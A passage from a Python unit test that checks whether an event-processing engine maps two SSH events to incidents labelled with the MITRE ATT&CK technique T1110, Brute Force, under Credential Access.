            self.assertEqual(self.engine.process_event(conn, "e-ssh-upper"), "MAPPED")
            self.assertEqual(self.engine.process_event(conn, "e-ssh-lower"), "MAPPED")
            conn.commit()

            for inc_id in ("inc-ssh-1", "inc-ssh-2"):
                row = conn.execute(
                    "SELECT technique_id, technique_name, tactic FROM threat_context WHERE incident_id = ?",
                    (inc_id,),
                ).fetchone()
                self.assertIsNotNone(row)
                self.assertEqual((row["technique_id"], row["technique_name"], row["tactic"]), ("T1110", "Brute Force", "Credential Access"))


if __name__ == '__main__':

    unittest.main()
